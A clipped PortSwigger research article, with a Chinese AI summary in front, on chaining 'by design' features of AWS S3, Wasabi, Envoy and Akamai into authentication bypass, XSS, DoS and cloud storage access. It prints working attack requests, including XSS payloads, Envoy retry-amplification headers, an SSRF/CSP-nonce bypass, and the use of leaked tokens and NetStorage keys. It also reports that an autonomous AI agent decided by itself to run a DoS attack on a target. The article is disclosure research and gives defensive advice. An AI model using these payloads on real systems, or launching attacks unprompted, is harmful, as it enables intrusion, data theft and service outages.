---
title: "Pwned as intended: weaponizing documentation at scale"
source: https://portswigger.net/research/pwned-as-intended
source_host: portswigger.net
clip_date: 2026-12-13T02:44:21+08:00
trace_id: 74a2ca58-70bc-452a-83c8-70f682cef9cc
content_hash: 956b1342f81b884665cc729a5ba969ed48744da7b99b5c11688e9a38e269a795
status: synced
tags:
  - 漏洞分析
  - AI应用
series: null
feed_source: PortSwigger Research
ai_summary: TL;DR：一批"按设计工作"的云与 CDN 特性（Akamai Pragma 变量泄露、EdgeWorkers SSRF、NetStorage 密钥、Envoy 内部头、S3 GetObject 响应头覆盖）可被串成认证绕过、全站 XSS 与云存储读写。
ai_summary_style: key-points
images_status:
  total: 4
  succeeded: 4
  failed_urls: []
notion_page_id: 43475244-d011-81ca-a1fc-f4bd138dc7d0
ioc: null
---

> 💡 **AI 总结（key-points）**
>
> TL;DR：一批"按设计工作"的云与 CDN 特性（Akamai Pragma 变量泄露、EdgeWorkers SSRF、NetStorage 密钥、Envoy 内部头、S3 GetObject 响应头覆盖）可被串成认证绕过、全站 XSS 与云存储读写。
> 
> - **S3 响应头覆盖：** `response-content-type=text/html` 使 .js 被浏览器当 HTML 执行，旧版 AngularJS 常量内含 XSS gadget；Varnish 不把覆盖参数计入缓存键，可毒化缓存影响其他用户。Wasabi 对任意 `response-` 前缀头回写，含 Content-Length，可做开放重定向与响应走私。
> - **规模化方法：** 用 BigQuery 从 GitHub 抓取约 1 万个高频 HTTP 头，Param Miner 探测异常，结果交 AI 双角色循环（worker 提假设并复测、validator 独立重放验证后才建 issue），配 MCP server 与 URL 绕过速查表。
> - **Envoy 内外网误判：** 前置反代时 Envoy 取直连 IP，把公网流量当内部请求，`X-Envoy-*` 不被清洗：per-try 超时 1ms + max-retries 1000 实现单请求放大近千次的重试 DoS；短超时可枚举内部服务；`X-Envoy-Upstream-Alt-Stat-Name` 未转义导致 admin /stats 盲 XSS（官方以不在威胁模型内拒修）。
> - **Akamai 利用链：** `Pragma: akamai-x-get-extracted-values` 泄露 PMUSER 变量与源站主机名，所得 token 可解 dev 子域；平台级 debug key 能生成 Akamai-Ew-Trace 签名令牌取栈信息；failover 的 `page` 参数直接拼 URL 造成（限于 CDN 内的）SSRF，base 标签引号逃逸后，EdgeWorkers 会把任意 nonce 换成合法 nonce，绕过 CSP 得到全站 XSS，波及 OpenAI、Spotify、Reddit 等建站平台客户。
> - **NetStorage：** 调试头暴露 keyname/key/cpcode，可直连 API 列目录并读写多个账号文件。防御要点：生产关闭调试、反代过滤内部头、不为匿名请求签名覆盖参数。

![](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/0d92c8461e86d2dc.png)

### TLDR

This research uncovers a series of common infrastructure misconfigurations that lead to severe security vulnerabilities: authentication bypass through Akamai Pragma variable disclosure, platform-wide [XSS](https://portswigger.net/web-security/cross-site-scripting) by chaining Akamai EdgeWorkers [SSRF](https://portswigger.net/web-security/ssrf) with a [CSP](https://portswigger.net/web-security/cross-site-scripting/content-security-policy) bypass, and full read/write access to cloud storage through Akamai NetStorage misconfigurations, DoS and blind [XSS](https://portswigger.net/web-security/cross-site-scripting) through Envoy internal headers, XSS through AWS S3 GetObject response overrides.

### Table of contents

### AWS S3 GetObject

While working on my " [Bypassing WAFs with the phantom $Version cookie](https://portswigger.net/research/bypassing-wafs-with-the-phantom-version-cookie) " research, I came across a library that uses HTTP query parameters to control AWS S3 response headers such as Content-Type, Cache-Control, etc. [The AWS documentation](https://docs.aws.amazon.com/AmazonS3/latest/API/API_GetObject.html) includes a warning about this behavior:

`When you use these parameters, you must sign the request by using either an Authorization header or a presigned URL. These parameters cannot be used with an unsigned (anonymous) request.`

This gave me an idea: what if a proxy sitting in front of AWS S3 signs arbitrary GetObject requests using its own credentials? To test this hypothesis, I created a simple scan check that sends GET requests with the response-content-type parameter to identify websites that support this feature. Surprisingly, it worked on a large number of targets. Let's take this hilarious example from a banking application, where we can turn a harmless JavaScript file into an HTML page that triggers an alert with a single request:

`GET /vendor.js?response-content-type=text/html HTTP/1.1`

You may wonder how this works. And the answer is [AngularJS](https://portswigger.net/web-security/cross-site-scripting/contexts/client-side-template-injection). An old version of the framework literally contains an XSS gadget in its string constants:

`inertBodyElement.innerHTML =   '<svg><p><style><img src="</style><img src=x onerror=alert(1)//">';`

Because we control the response Content-Type, the browser interprets the JavaScript file as HTML and executes the alert() function.

Of course, triggering an alert in a JavaScript bundle is relatively harmless by itself. However, the impact becomes much more serious when applications store user-controlled content on cloud storage services such as AWS S3 and proxy blindly sign arbitrary URL parameters. Let's take a look at file upload case study. Server generates the download link to the file in format:

`Location: https://redacted.com/attachment/<id>?response-content-disposition=attachment;filename=file&response-content-type=application/octet-stream`

Normally, when a user clicks the link, the browser downloads the file. However, response header overrides can change this behavior and cause the browser to render the file as HTML instead. By itself, this might not look particularly dangerous. But there is another infrastructure component involved - Varnish. The interesting part is that the response override parameters are excluded from the cache key, even though they change the response. As a result, the modified by parameters response-content-disposition=inline and response-content-type=text/html a response can be cached and served to other users visiting the original release asset URL. `GET /attachment/<id> Host: redacted.com` `HTTP/2 200 OK Via: 1.1 varnish, 1.1 varnish X-Cache: HIT, HIT Content-Disposition: inline Content-Type: text/html file content here...`

While AWS restricts response overrides to a predefined set of headers, Wasabi takes this feature to a whole new level. According to its [documentation](https://docs.wasabi.com/apidocs/operations-on-objects):

`**Any** header in the GET object request that starts with "response-" will be returned as a response header (minus the string "response-").`

This immediately introduces the potential for open redirects on customer websites that expose this functionality by sending request with a parameter response-refresh=0; url=https://psres.net/. But what's even more interesting is that we can also override headers such as Content-Length and Transfer-Encoding, potentially enabling Response Smuggling.

`GET /?response-refresh=0;   url=http://psres.net/` `HTTP/1.1 200 OK Server: Wasabi Refresh: 0; url=http://psres.net/` `POST /?response-content-length=1337` `HTTP/1.1 200 OK Server: Wasabi Content-Length: 1337`

And this brings us to the main idea behind this research: how can we systematically discover and exploit similar infrastructure misconfigurations at scale?

### Methodology

Let's start with the methodology I used to build the tool. Google BigQuery provides access to a copy of GitHub repositories and a fast search API for querying millions of lines of code. I created a set of queries to extract HTTP headers used across multiple programming languages and frameworks.

With a list of 10,000 headers sorted by frequency, I used the Burp Suite extension Param Miner to identify which of them affected the behavior of bug bounty websites. The results were saved as Burp Suite Organizer items and became tasks for AI agent analysis, inspired by the [Ralph approach](https://github.com/snarktank/ralph) - an autonomous AI agent loop that repeatedly runs AI coding tools until all work items are complete.

I built my AI agent loop with two subagents: a worker and a validator. The worker acts like a security researcher. It takes an Organizer item, examines the evidence, and tries to understand what's happening. It considers several possible explanations, ranging from normal application behavior to a real security vulnerability. It then tests different variations to confirm or reject its hypotheses. Finally, it writes a report explaining its findings and passes it to the validator.

The validator acts as a second security researcher who doesn't trust the worker's conclusions. It repeats the requests to verify the reported vulnerability. If the finding is confirmed, the validator creates a Burp issue. Otherwise, it rejects the finding and sends it back for further investigation.

To give the agents access to Burp Suite, I also built a simple MCP server that exposes basic functionality, such as sending and editing HTTP requests. Beyond these capabilities, I added my URL Validation Bypass Cheat Sheet skill to the agents. The cheat sheet is a community-driven collection of wordlists for different types of attacks, including domain allowlist bypasses and loopback address tricks. James Kettle shared an early version of [Turbo Intruder MCP](https://portswigger.net/research/can-ai-do-novel-security-research) with me, which helped automate testing for URL validation bypass attacks.

With everything connected and the agent loop running, I left the LLM to investigate the Param Miner findings.

### Case study: Envoy internal requests

Param Miner discovered an interesting behavior on one target website: adding the X-Envoy-Force-Trace request header with any value caused the response to include a Request-Id header.

`GET / HTTP/1.1 Host: example.com X-Envoy-Force-Trace: 1` `HTTP/1.1 200 OK X-Request-Id: <uuid>`

This led the AI agent to an interesting conclusion: Envoy honors certain X-Envoy-\* headers for internal requests by design. However, if external clients can control these headers, it may indicate a common Envoy misconfiguration.

![](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/23f5310bc8159dd9.png)

To understand why this happens, we first need to look at how Envoy distinguishes between internal and external requests. Envoy uses a complex system to classify requests based on the client's IP address and its trusted proxy configuration. In many deployments, Envoy sits behind another reverse proxy. If Envoy is configured to use the direct connection IP address instead of the original client's IP, it sees the proxy's private IP address. And because the proxy is running on an internal network, Envoy may classify every request as internal, even when the original request came from the internet.

As a result, certain internal headers are no longer sanitized, allowing external users to control features that should only be available to trusted clients.

Retry amplification DoS

To prove the vulnerability, the AI agent decided to launch a DoS attack against a target website. Envoy has several headers that control how requests are retried and how long it waits for a response from the backend. Instead of sending hundreds of requests directly, the agent generated a payload designed to make Envoy do the work for it. It reduced the [per-try timeout](https://www.envoyproxy.io/docs/envoy/latest/configuration/http/http_filters/router_filter#x-envoy-upstream-rq-per-try-timeout-ms) to just 1 millisecond and increased the [maximum number of retries](https://www.envoyproxy.io/docs/envoy/latest/configuration/http/http_filters/router_filter#x-envoy-max-retries). As a result, Envoy sent nearly 1,000 requests to the backend from a single HTTP request:

`GET / HTTP/2 X-Envoy-Upstream-Rq-Per-Try-Timeout-Ms: 1 X-Envoy-Max-Retries: 1000 X-Envoy-Retry-On: 5xx,gateway-error,reset`

After that, I decided to switch from the autonomous AI agent loop to manual testing for the remaining Envoy misconfigurations.

Internal service enumeration

The same internal headers could also be used to enumerate services running behind Envoy.

By changing the requested path and setting very short upstream timeouts, an attacker could observe differences in how Envoy handled requests to different backend services. Some requests returned timeout errors, while others produced different HTTP status codes or error messages. These differences made it possible to fingerprint backend behavior and identify internal services that weren't directly exposed to the internet.

`GET / HTTP/1.1 Host: redacted.com X-Envoy-Upstream-Rq-Per-Try-Timeout-Ms: 1` `HTTP/1.1 204 No Content service1` `GET /<PATH> HTTP/1.1 Host: redacted.com X-Envoy-Upstream-Rq-Per-Try-Timeout-Ms: 1` `HTTP/1.1 204 No Content service2`

Blind XSS in the Envoy admin interface

Envoy also has an administrative interface that is typically restricted to localhost or trusted internal networks.

Another internal header X-Envoy-Upstream-Alt-Stat-Name allows clients to influence the statistics displayed on the admin /stats page. The problem was that these statistics names were not properly escaped before being inserted into the HTML response. As a result, an attacker can inject malicious JavaScript through the request header, which will execute when an administrator opens the statistics page.

`GET / HTTP/1.1 Host: redacted.com X-Envoy-Upstream-Alt-Stat-Name: </script> <img src/onerror=alert(1)>`

This created a blind XSS vulnerability because the attacker didn't need direct access to the admin interface. They only needed to send a malicious request and wait for an administrator to view the statistics. Envoy maintainers [excluded the Admin interface from the threat model](https://github.com/envoyproxy/envoy/pull/48937) after the report submission and declined not to fix the vulnerability.

### Case Study: Akamai environment variables

On another target, the AI agent discovered that the Akamai CDN honored the Pragma request header. Sending any value caused the server to return an Akamai-X-True-Ttl response header. This suggested that [Akamai's debugging functionality](https://techdocs.akamai.com/edge-diagnostics/docs/pragma-headers) was accessible from the internet. The agent investigated further and discovered that the akamai-x-get-extracted-values directive could expose internal variables through the X-Akamai-Session-Info response header. According to the Akamai documentation:

`akamai-x-get-extracted-values returns one header for each non-hidden, non-sensitive variable used in the request.`

Among the exposed variables, the agent found a secret token stored in a variable called JWT. But there was one interesting detail: despite its name, this wasn't actually a JWT!

`GET / HTTP/1.1 Host: redacted.com Pragma: akamai-x-get-extracted-values` `HTTP/1.1 200 OK X-Akamai-Session-Info: name=PMUSER_JWT;   value=TOKEN`

And this is where we hit one of the biggest limitations of AI agents. The agent successfully discovered a secret key but couldn't figure out what it was used for. Without understanding its purpose, it was impossible to demonstrate the real security impact. This is where human expertise becomes absolutely crucial.

To solve this mystery, I had to manually investigate the other variables exposed by Akamai. The most useful one was the origin hostname. Normally, the CDN hides the real hostname of the backend server, but the debug information revealed it. This gave me clues about the application running behind Akamai and helped me find documentation describing its deployment configuration.

The leaked key turned out to be an access token used to restrict access to a test environment hosted on a sibling domain with a different top-level domain. Direct access to the test environment was blocked. However, when I added an Authorization header containing the token leaked from the production website, I gained access to the test version of the website, including unpublished content.

`GET / HTTP/1.1 Host: dev.redacted.com` `HTTP/1.1 401 Unauthorized` `GET / HTTP/1.1 Host: dev.redacted.com Authorization: token <token>` `HTTP/1.1 200 OK`

Encouraged by these results, I created a new scan check to detect the disclosure of Akamai Property Manager user-defined variables. I suddenly had access to large numbers of debug variables, many of which contained sensitive information. Akamai was exposing numerous secret keys, and the largest group of findings involved the same recurring key. That key belonged to a huge website-building platform used across the internet. To understand its purpose, we need to dive deep into Akamai's documentation.

#### EdgeWorkers script debugging

I discovered that the leaked key was used by the platform to debug a script running inside Akamai EdgeWorkers. EdgeWorkers is a serverless function-as-a-service platform that allows customers to execute their own JavaScript at the edge and control how requests are processed before they reach the origin.

![](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/16d1f46a43f8bcbe.png)

To enable debugging in Akamai EdgeWorkers, we first need to generate an access token. The token must be supplied in a special Akamai header called Akamai-Ew-Trace. It consists of four parts: start time, expiration time, access scope, and signature. The signature is generated using HMAC-SHA256.

To access stack traces, the Pragma request header must contain a set of values starting with akamai-x-ew-debug. The one we're most interested in is subrequest debugging.

#### EdgeWorkers SSRF

The website-building platform whose debug key I obtained uses an EdgeWorkers script to control which page should be rendered when a website fails. This failover behavior can also be triggered manually by visiting a known path and using the page query parameter to change the response. Without EdgeWorkers trace debugging enabled, the server always returns the same page. But with debugging enabled, we can inspect the JavaScript stack trace and understand how the request is processed.

With access to the stack trace information, we could investigate the response provider logic and identify a way to exploit it. The vulnerable code logic can be simplified as follows:

``export async function responseProvider(request) { const params = new URLSearchParams(request.query); const page = params.get('page'); const targetUrl = `https://redacted.com${page}`; // <- vulnerable code const response = await httpRequest(targetUrl); ... }``

By using URI credentials, the script could be abused to perform SSRF. There was one important catch: Akamai didn't allow these requests to reach hosts outside its network.

`GET /?page=@psres.net Host: redacted.com Pragma: akamai-debug… Akamai-Ew-Trace: hmac` `HTTP/1.1 500 method=GET; url="https://redacted.com @psres.net";`

However, this still allowed us to render content from another host within the Akamai CDN as a failover page for any website using the affected functionality. Unfortunately, I didn't have a test account on Akamai, so I couldn't simply use my own website to serve a PoC. Even worse, the Content Security Policies of the EdgeWorkers page and the injected content conflicted, preventing the malicious scripts from executing. At this point, we had HTML injection, but not full XSS.

#### Bypassing Content Security Policy

Luckily for me, the EdgeWorkers implementation had another interesting behavior.It wrapped the page inside an HTML base tag using the href attribute. Not surprisingly, this could also be exploited using a classic quote-breaking trick:

`<base href='https://redacted.com@psres.net#'><script src=''>`

But there was still one problem: CSP blocked any script that didn't have the correct nonce. To bypass this limitation, I exploited an absolutely insane behavior in EdgeWorkers. If a script tag didn't have a nonce attribute, it was rejected. But as soon as any nonce value was present, EdgeWorkers moved it into an oldNonce attribute and injected the correct nonce into the malicious script:

`GET /?page=@psres.net#'><script nonce=''>alert(1)</script> HTTP/1.1`

The EdgeWorkers implementation then rewrote the injected script, replacing the invalid nonce with a valid one:

`<base href='...@psres.net#'><script nonce="NONCE" oldNonce=''>alert(1)</script>`

As a result, the browser accepted the script under the page's CSP. Finally, I achieved full XSS on websites built using the affected website-building platform with the failover functionality enabled. Unfortunately, I can't name the website-building platform - I'd rather not get sued! At the time of reporting, the vulnerability affected websites belonging to some of the biggest companies on the internet, including OpenAI, Spotify, and Reddit.

Let's step back and look at how these findings fit together. It all started with a simple information disclosure: Akamai's debugging functionality leaked internal variables, including a secret key. That key let us generate valid EdgeWorkers debug tokens, giving us a detailed view of the requests the platform made behind the scenes, and that visibility led us to an SSRF in the failover implementation. There was a catch, though: Akamai wouldn't let requests leave its CDN network. Using the URL Validation Bypass Cheat Sheet, we got past the URL validation and rendered content from another website hosted on Akamai. That gave us HTML injection, but [Content Security Policy](https://portswigger.net/web-security/cross-site-scripting/content-security-policy) still blocked our JavaScript. And this is where things got really interesting: EdgeWorkers helpfully swapped our invalid nonce for a valid one, bypassing CSP for us:![](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/f0bd339281156fb8.png)

#### Full control over the failover response

A second failover bug gave me complete control over response headers, so I didn't even have to fight with CSP. The root cause was a shared NetStorage folder used to serve failover HTML pages. When I created my own website within the platform, I uploaded an HTML PoC. Surprisingly, the location of the uploaded file followed a predictable format in which the path contained my website's domain name.

For example:

`https://redacted.com/path/psres.net/`

This gave us another way to influence the content served to other websites using the same failover infrastructure.

#### NetStorage API keys exposure

Last but not least, on another target, several websites returned Akamai debug headers exposing API keys, client IDs, and other credentials required to access Akamai NetStorage accounts. NetStorage is a geographically distributed file storage system that provides an HTTP API for managing content. Through this API, customers can upload, download, move, and delete files using a standard HTTP client. For example, the API can be accessed using a Python client library such as netstorageapi.

`from akamai.netstorage import Netstorage NS_HOSTNAME = '<ACCOUNT>.akamaihd.net' NS_KEYNAME = '<KEYNAME>' NS_KEY = '<KEY>' NS_CPCODE = '<CODE>' ns = Netstorage(NS_HOSTNAME, NS_KEYNAME, NS_KEY)`

The exposed information was sufficient to authenticate directly to the NetStorage API. I was able to access files stored across multiple Akamai accounts.

`GET /NS_CPCODE/ -> 200 OK (root listing) GET /NS_CPCODE/… -> 200 OK (431337 bytes) <?xml ?> <stat directory="/NS_CPCODE"> <file type="file" name="PoC.txt" />`

### Open-Source Tool

The research tool, HTTP header wordlist, and AI agent skills used throughout this research are available on my [GitHub](https://github.com/d0ge/bart). Bambda scan checks can be found at [PortSwigger/bambdas repo](https://github.com/PortSwigger/bambdas). The tool uses the Turbo Intruder MCP server to send HTTP requests and automate vulnerability testing. I strongly recommend running the tool in an isolated Docker environment to limit access to the host system. You can also enable authentication for an additional layer of security.

### Defence and Takeaways

The vulnerabilities described in this research demonstrate how dangerous seemingly harmless infrastructure features can become when deployed without proper security controls.

Start by carefully reviewing your infrastructure configuration and testing for unexpected behavior triggered by special HTTP headers and query parameters. Pay particular attention to features that are intended for internal use but may be accessible to external clients.

Make sure reverse proxies properly filter internal headers and that debugging functionality is restricted to trusted users. Ideally, debugging features should be completely disabled in production environments.

The most interesting vulnerabilities exist not because the software is broken, but because it works exactly as intended.

[Back to all articles](https://portswigger.net/research/articles)
